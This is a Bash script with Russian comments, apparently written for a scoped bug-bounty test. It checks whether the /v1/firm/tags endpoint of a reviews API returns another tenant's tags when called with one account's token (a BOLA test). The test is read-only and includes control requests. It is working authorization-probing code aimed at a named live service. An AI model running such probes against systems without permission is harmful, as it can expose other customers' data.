#!/usr/bin/env bash
# firm_tags_bola.sh — Шаг 12.6: BOLA на GET /v1/firm/tags (кандидат №16 из API.md).
#
# Контекст: в шаге 3 эндпоинт был помечен «тест неинформативен» — у обоих аккаунтов не было
# тегов, поэтому нельзя было отличить «403» от «200 с пустым списком». Теперь теги создавать
# умеем (ReviewTag[noun]/[adj]), поэтому проверка стала осмысленной.
#
# Проверяем: ACC1-токен + id=<UUID фирмы ACC2> -> отдаёт ли ЧУЖИЕ теги.
# Только ЧТЕНИЕ, один запрос на объект, без перебора. Свои теги для контроля не нужны —
# контроль делаем на СВОЕЙ фирме тем же токеном.
# Usage: bash _tools/firm_tags_bola.sh
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh
H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
J1="${MR_ACC1_JWT:-}"
OUT="_session/_tmp/firm_tags_bola.txt"; W=/tmp/mrtagb; rm -rf "$W"; mkdir -p "$W"; : > "$OUT"
log(){ echo "$@" | tee -a "$OUT"; }

MY_FIRM=96978      # ACC1
OTHER_FIRM=97071   # ACC2 (чужой для этого токена)

uuid_of(){ # $1 = firm_id -> UUID из ПУБЛИЧНОГО get-firm (без JWT)
  curl -s -m 30 -g -H "$H_BB" "$API/widget/get-firm/$1" -o "$W/wf_$1.json" -w '%{http_code}' >/dev/null
  python3 -c "
import json,re
try: s=json.dumps(json.load(open('$W/wf_$1.json',encoding='utf-8')),ensure_ascii=False)
except Exception: raise SystemExit
m=re.search(r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}', s)
print(m.group(0) if m else '')" 2>/dev/null
}

log "=== FIRM/TAGS BOLA TEST $(date -Is) ==="
log "токен: ACC1 ($MY_FIRM) · чужой объект: ACC2 ($OTHER_FIRM)"
log ""

U_MY=$(uuid_of $MY_FIRM);  sleep 2
U_OTHER=$(uuid_of $OTHER_FIRM); sleep 2
log "UUID своей фирмы : ${U_MY:-не найден}"
log "UUID чужой фирмы : ${U_OTHER:-не найден}"
log ""

log "### [1] КОНТРОЛЬ: свой токен + своя фирма (должно 200)"
C1=$(curl -s -m 30 -g -H "Authorization: Bearer $J1" -H "$H_BB" \
     "$API/firm/tags?id=$U_MY" -o "$W/mine.json" -w '%{http_code}')
log "    -> $C1"
log "    body: $(head -c 300 "$W/mine.json")"
sleep 3

log ""
log "### [2] АТАКА: свой токен ACC1 + ЧУЖАЯ фирма ACC2 (ждём 403/404)"
C2=$(curl -s -m 30 -g -H "Authorization: Bearer $J1" -H "$H_BB" \
     "$API/firm/tags?id=$U_OTHER" -o "$W/other.json" -w '%{http_code}')
log "    -> $C2"
log "    body: $(head -c 400 "$W/other.json")"
sleep 3

log ""
log "### [3] КОНТРОЛЬ без JWT (должен быть отказ)"
C3=$(curl -s -m 30 -g -H "$H_BB" "$API/firm/tags?id=$U_OTHER" -o "$W/noauth.json" -w '%{http_code}')
log "    -> $C3"
log "    body: $(head -c 200 "$W/noauth.json")"
sleep 2

log ""
log "=== ВЕРДИКТ ==="
python3 - "$W" "$C1" "$C2" "$C3" <<'PY' | tee -a "$OUT"
import json, os, sys
W, c1, c2, c3 = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
def load(n):
    try: return json.load(open(os.path.join(W,n),encoding='utf-8'))
    except Exception as e: return {'__err__':str(e)}
mine, other, noauth = load('mine.json'), load('other.json'), load('noauth.json')

def tags_of(d):
    dd = d.get('data') if isinstance(d, dict) else d
    return dd if isinstance(dd, list) else []

print(f"своя фирма  : HTTP {c1} · тегов: {len(tags_of(mine))}")
print(f"чужая фирма : HTTP {c2} · тегов: {len(tags_of(other))}")
print(f"без JWT     : HTTP {c3}")
print()
if c2.startswith('2') and 'data' in json.dumps(other):
    body = json.dumps(other, ensure_ascii=False)
    if body == json.dumps(mine, ensure_ascii=False):
        print("!! Ответ идентичен своему -> UUID не влияет (эндпоинт игнорирует id) — не BOLA, а баг фильтра.")
    else:
        print("!! 200 на чужой фирме -> проверить, ЧЬИ теги вернулись (BOLA-кандидат).")
else:
    print(f"BOLA нет: на чужую фирму отказ ({c2}). Тенант-изоляция firm/tags работает.")
PY

log ""
log "готово (изменений состояния не было — только GET)"